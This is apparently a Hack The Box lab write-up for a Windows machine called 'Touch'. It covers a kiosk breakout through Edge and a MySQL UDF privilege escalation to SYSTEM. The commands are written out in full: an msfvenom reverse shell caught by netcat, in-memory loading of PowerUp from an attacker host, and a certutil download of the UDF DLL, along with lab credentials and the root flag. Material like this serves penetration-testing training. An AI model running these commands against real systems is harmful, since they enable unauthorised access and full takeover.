---
title: Touch
type: htb-writeup
source: Hack The Box
platform: Windows
status: complete
completion: completed
tags: [htb, writeup, windows, kiosk-escape, mysql, udf, privilege-escalation, completed]
---

# Touch

Target: `touch.htb` (10.129.138.1) — add to `/etc/hosts` first.

## nmap

```bash
nmap -T5 -sV -p- -sC --reason --open -A -o touch 10.129.138.1
```

```text
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
3389/tcp open  ms-wbt-server Microsoft Terminal Service
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
8443/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-cors: GET POST PUT OPTIONS
|_http-title: Did not follow redirect to /login
```

## ffuf — API endpoint discovery

8443 redirects to `/login`.

![Login page on 8443](images/touch-01-login.png)

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt -u http://touch.htb:8443/FUZZ -mc 200
```

```text
api/status              [Status: 200, Size: 116, Words: 3, Lines: 1, Duration: 76ms]
```

### `/api/status`

```bash
curl -s http://touch.htb:8443/api/status | jq .
```

```json
{
  "device": "Nexion DeviceHub DH-100",
  "serial": "NX-DH-2024-B7042",
  "firmware": "1.4.2",
  "status": "online",
  "uptime": 28685
}
```

### Dashboard

The DeviceHub dashboard exposes scanner/printer devices with masked **username/password** fields behind a `show` toggle, and a recent-activity log of admin/failed logins.

![Nexion DeviceHub dashboard with masked device credentials](images/touch-02-dashboard.png)

The `show` toggle reveals both devices' credentials client-side (same pair for scanner and printer):

| Source                          | Username    | Password     |
| ------------------------------- | ----------- | ------------ |
| DeviceHub scanner/printer cards | `KioskUser` | `K!0sk2026#` |

## nxc — validate credentials

No SMB (445) or LDAP, so test against the open services: WinRM (5985) and RDP (3389). `(Pwn3d!)` on winrm = admin + shell.

```bash
nxc winrm touch.htb -u 'KioskUser' -p 'K!0sk2026#'
nxc rdp   touch.htb -u 'KioskUser' -p 'K!0sk2026#'
```

## Foothold — RDP

`KioskUser` / `K!0sk2026#` is valid for RDP. Logged on as `KIOSK-042\KioskUser` (local account).

```bash
xfreerdp3 /v:10.129.138.1 /u:KioskUser /p:'K!0sk2026#' /cert:ignore /dynamic-resolution +clipboard
```

```text
[INFO] client_common_save_session_info: Logon Info V2 [KIOSK-042\KioskUser [1]]
```

- Server refuses plain RDP security (`SSL_NOT_ALLOWED_BY_SERVER`); freerdp negotiates TLS automatically, so the session still connects.
- `+clipboard` enables copy/paste into the session for transferring tooling.

The RDP session drops straight into a locked-down **HTB Airways self check-in kiosk** rather than a normal desktop — no Start menu, no Explorer, no shell.

![Self check-in kiosk shell on login](images/touch-03-kiosk-checkin.png)

![Booking lookup with on-screen keyboard](images/touch-04-booking-lookup.png)

## Kiosk breakout

The goal is to escape the kiosk app into a real shell. The device-control UI turns out to be the way out.

**1. Trigger an error dialog.** Powering off the scanner raises a `Nexion DocReader SR-4200` error (`SCN-ERR-4092`) containing a clickable support hyperlink.

![Scanner error dialog with a clickable support link](images/touch-05-scanner-error.png)

**2. Follow the link to launch a browser.** Clicking the hyperlink opens **Microsoft Edge** — a full application outside the kiosk sandbox.

![Hyperlink opens a full Edge window, escaping the kiosk](images/touch-06-edge-breakout.png)

From a full browser I can reach the local filesystem by browsing to `file:///C:/`, which Edge renders as an **"Index of C:\"** directory listing — effectively a file manager outside the kiosk.

**3. Spawn a shell.** Browsing to / launching `cmd.exe` from the file listing gives an interactive command prompt as `KioskUser`.

```text
C:\Users\KioskUser\Downloads>
```

![file:/// browsing of C:\ in Edge, with a cmd.exe shell as KioskUser](images/touch-07-cmd-shell.png)

Shell confirmed as `KIOSK-042\KioskUser`. Notable from the `C:\` listing for later: `MySQL\`, `inetpub\`, and `Recovery\`.

## Stable reverse shell

The kiosk `cmd.exe` is fragile, so I swapped it for a proper reverse shell. A stageless `shell_reverse_tcp` is caught by plain netcat — no Metasploit handler needed.

```bash
# Attacker: generate the payload (stageless → nc-compatible)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.17 LPORT=1337 -f exe -o PAYLOAD.exe

# Attacker: listener
nc -lvp 1337
```

Transfer `PAYLOAD.exe` to the box (HTTP/`certutil`) and run it from the kiosk `cmd.exe`, then catch the callback:

```text
listening on [any] 1337 ...
connect to [10.10.14.17] from touch.htb [10.129.138.1] 64823
Microsoft Windows [Version 10.0.26100.9457]
(c) Microsoft Corporation. All rights reserved.

c:\Users\KioskUser\Desktop>
```

Foothold shell as `KIOSK-042\KioskUser`. `user.txt` is on this Desktop.

## Privesc enumeration

Target is Windows 11 24H2 (build 26100), so AMSI/Defender is current. Start with the fast manual checks, then PowerUp loaded in-memory:

```cmd
whoami /priv
whoami /groups
```

```powershell
powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.17:8000/PowerUp.ps1'); Invoke-AllChecks"
```

PowerUp (`/usr/share/windows-resources/powersploit/Privesc/PowerUp.ps1`) is old and often AMSI-blocked on 24H2 — load it in-memory to avoid the on-disk scan; fall back to winPEAS or manual checks if it is killed.

### PowerUp findings

Invoke-AllChecks returned a clear win — the **MySQL80** service runs as `LocalSystem`, and both its binary and directory are writable by `NT AUTHORITY\Authenticated Users` (which includes `KioskUser`):

| Check | Finding |
| --- | --- |
| Modifiable Service Files | `MySQL80` → `C:\MySQL\bin\mysqld.exe` writable (`GenericWrite`), runs as `LocalSystem` |
| `%PATH%` .dll Hijacks | `C:\MySQL\bin` is writable and on `%PATH%` → plant `wlbsctrl.dll` |
| Registry Autologon | `KioskUser` present, password empty |

`C:\MySQL\my.ini` confirms the service config (basedir `C:/MySQL`, port 3306, bind `127.0.0.1`).

```
AbuseFunction : Install-ServiceBinary -Name 'MySQL80'
```

Caveat: PowerUp reported `CanRestart : False`, so I cannot restart `MySQL80` as `KioskUser`. The service-binary / DLL-hijack route both need a restart or reboot — **dead end on this box** (no reboot allowed). Pivot: exploit the MySQL service from the inside instead (UDF, below), which runs in the already-live `mysqld` process as SYSTEM — no restart needed.

## MySQL UDF privesc

> [!note] Note to self — what a UDF is and why this worked
> A **UDF (User-Defined Function)** lets MySQL load a compiled native library (`.dll` on Windows, `.so` on Linux) and expose its functions as callable SQL. The Metasploit library `lib_mysqludf_sys` adds `sys_eval()` (returns command output) and `sys_exec()` (returns exit code), which run **OS commands**.
>
> Two facts on this server turned that into SYSTEM:
> 1. The **MySQL80 service runs as `LocalSystem`**, so anything executed *inside* the `mysqld.exe` process runs as SYSTEM.
> 2. I had **MySQL `root`** (which holds the `FILE` privilege) and the **`plugin_dir` was writable** by `Authenticated Users`.
>
> So I dropped the library into `plugin_dir`, registered `sys_eval` with `CREATE FUNCTION`, and called it — my command executed inside the already-running SYSTEM process. **No service restart, reboot, or binary swap was needed**, which is exactly why PowerUp's `CanRestart: False` on the writable `mysqld.exe` did not block me. I attacked the service from the inside, not by replacing it.

### Find DB credentials

Recursive `findstr` over the kiosk source tree leaks the app's DB credentials (widen the file mask to source/config extensions — `*.xml *.ini *.txt` misses `.ts`/`.json`):

```cmd
cd "C:\Program Files\HTB Airways\Kiosk"
findstr /s /i "password pwd user secret conn" *.ts *.json *.env *.config *.ini
```

```text
packages\backend\src\database\index.ts:  const defaults = { host: "127.0.0.1", port: 3306,
  user: "kiosk_app", password: "K!0sk_R3pl1ca#DB", database: "htb_airways" };
```

| Identity | Password | Notes |
| --- | --- | --- |
| `kiosk_app` | `K!0sk_R3pl1ca#DB` | app DB user — stepping stone, likely lacks `FILE`/plugin rights for UDF |

### Connect to MySQL

Bound to `127.0.0.1:3306`, so connect with the local client via the shell. Use one-shot `-e` queries (the interactive prompt hangs in a reverse shell):

```cmd
C:\MySQL\bin\mysql.exe -u kiosk_app -p"K!0sk_R3pl1ca#DB" -e "SELECT CURRENT_USER(); SHOW DATABASES;"
```

Connected as `kiosk_app@localhost`:

| CURRENT_USER() |
| --- |
| `kiosk_app@localhost` |

| Database |
| --- |
| `htb_airways` |
| `information_schema` |
| `performance_schema` |

No `mysql` database listed — `kiosk_app` is a low-privilege app account (no admin schema access), so it won't have the `FILE` privilege the UDF needs.

```cmd
C:\MySQL\bin\mysql.exe -u kiosk_app -p"K!0sk_R3pl1ca#DB" -e "SELECT user,host,File_priv FROM mysql.user;"
```

The UDF path needs a MySQL account with the `FILE` privilege (usually `root`). The root password is hardcoded in a maintenance script, not the source.

### Step 1 — Recover the MySQL root password

```cmd
type "C:\ProgramData\HTB Airways\refresh-dates.bat"
```

```text
@echo off
C:\MySQL\bin\mysql.exe -u root -pHTB@irw4ys_DB!2026 < "C:\ProgramData\HTB Airways\refresh-dates.sql" 2>nul
```

| Identity | Password |
| --- | --- |
| `root` | `HTB@irw4ys_DB!2026` |

### Step 2 — Confirm the UDF prerequisites

```cmd
C:\MySQL\bin\mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "SELECT user,host,File_priv FROM mysql.user WHERE user='root';"
C:\MySQL\bin\mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "SHOW VARIABLES LIKE 'plugin_dir';"
```

```text
user    host       File_priv
root    localhost  Y

Variable_name    Value
plugin_dir       C:\MySQL\lib\plugin\
```

`File_priv = Y` (root can load a library from disk) and `plugin_dir = C:\MySQL\lib\plugin\` (writable by Authenticated Users) — both prerequisites met.

### Step 3 — Serve the prebuilt UDF DLL from Kali

The DLL ships with Metasploit, so there is no compile step.

```bash
cp /usr/share/metasploit-framework/data/exploits/mysql/lib_mysqludf_sys_64.dll ~/Documents/HTB/touch.htb/
python3 -m http.server 8000
```

### Step 4 — Drop the DLL into plugin_dir (on target)

```cmd
certutil -urlcache -f http://10.10.14.17:8000/lib_mysqludf_sys_64.dll C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll
dir C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll
```

```text
****  Online  ****
CertUtil: -URLCache command completed successfully.

11/27/2026  02:16 AM             7,168 lib_mysqludf_sys_64.dll
```

### Step 5 — Register the UDF and execute as SYSTEM

`sys_eval` runs inside the `mysqld` process, which runs as `LocalSystem` — so no service restart is needed.

```cmd
C:\MySQL\bin\mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys_64.dll';"
C:\MySQL\bin\mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "SELECT sys_eval('whoami');"
```

```text
sys_eval('whoami')
nt authority\system
```

### Step 6 — Read root.txt

Output comes back hex-encoded; `CONVERT(... USING utf8)` decodes it inline.

```cmd
C:\MySQL\bin\mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "SELECT CONVERT(sys_eval('type C:\\Users\\Administrator\\Desktop\\root.txt') USING utf8);"
```

```text
root.txt: 0ea5a6deed6862c03a4775c88da7f2a4
```

Rooted as `nt authority\system`. Reusable technique: [MySQL UDF LPE](../../OSCP/Reference/CVE-Reference.md#mysql-udf-lpe).

Cleanup: `DROP FUNCTION sys_eval;` and delete `C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll`.

## Attack chain

```mermaid
flowchart TD
    A["nmap: 8443 web, 5985 WinRM, 3389 RDP"] --> B["/api/status leaks device serial"]
    B --> C["Dashboard show-toggle reveals<br/>KioskUser : K!0sk2026#"]

    subgraph Foothold
        C --> D["RDP as KioskUser<br/>lands in locked kiosk app"]
        D --> E["Power off scanner<br/>error dialog with clickable link"]
        E --> F["Link opens Edge browser<br/>escapes kiosk sandbox"]
        F --> G["Browse file:///C:/<br/>open cmd.exe"]
        G --> H["Stageless payload + nc<br/>stable shell as KioskUser"]
    end

    subgraph PrivEsc ["Privilege escalation"]
        H --> I["Enum: MySQL80 runs as LocalSystem"]
        I --> J["findstr source tree<br/>kiosk_app DB creds"]
        I --> K["refresh-dates.bat<br/>MySQL root password"]
        K --> L["Upload lib_mysqludf_sys_64.dll<br/>to writable plugin_dir"]
        L --> M["CREATE FUNCTION sys_eval"]
        M --> N["sys_eval runs inside mysqld<br/>= nt authority/system"]
    end

    J -. "low-priv, no FILE priv" .-> K
    N --> O["Read root.txt as SYSTEM"]
```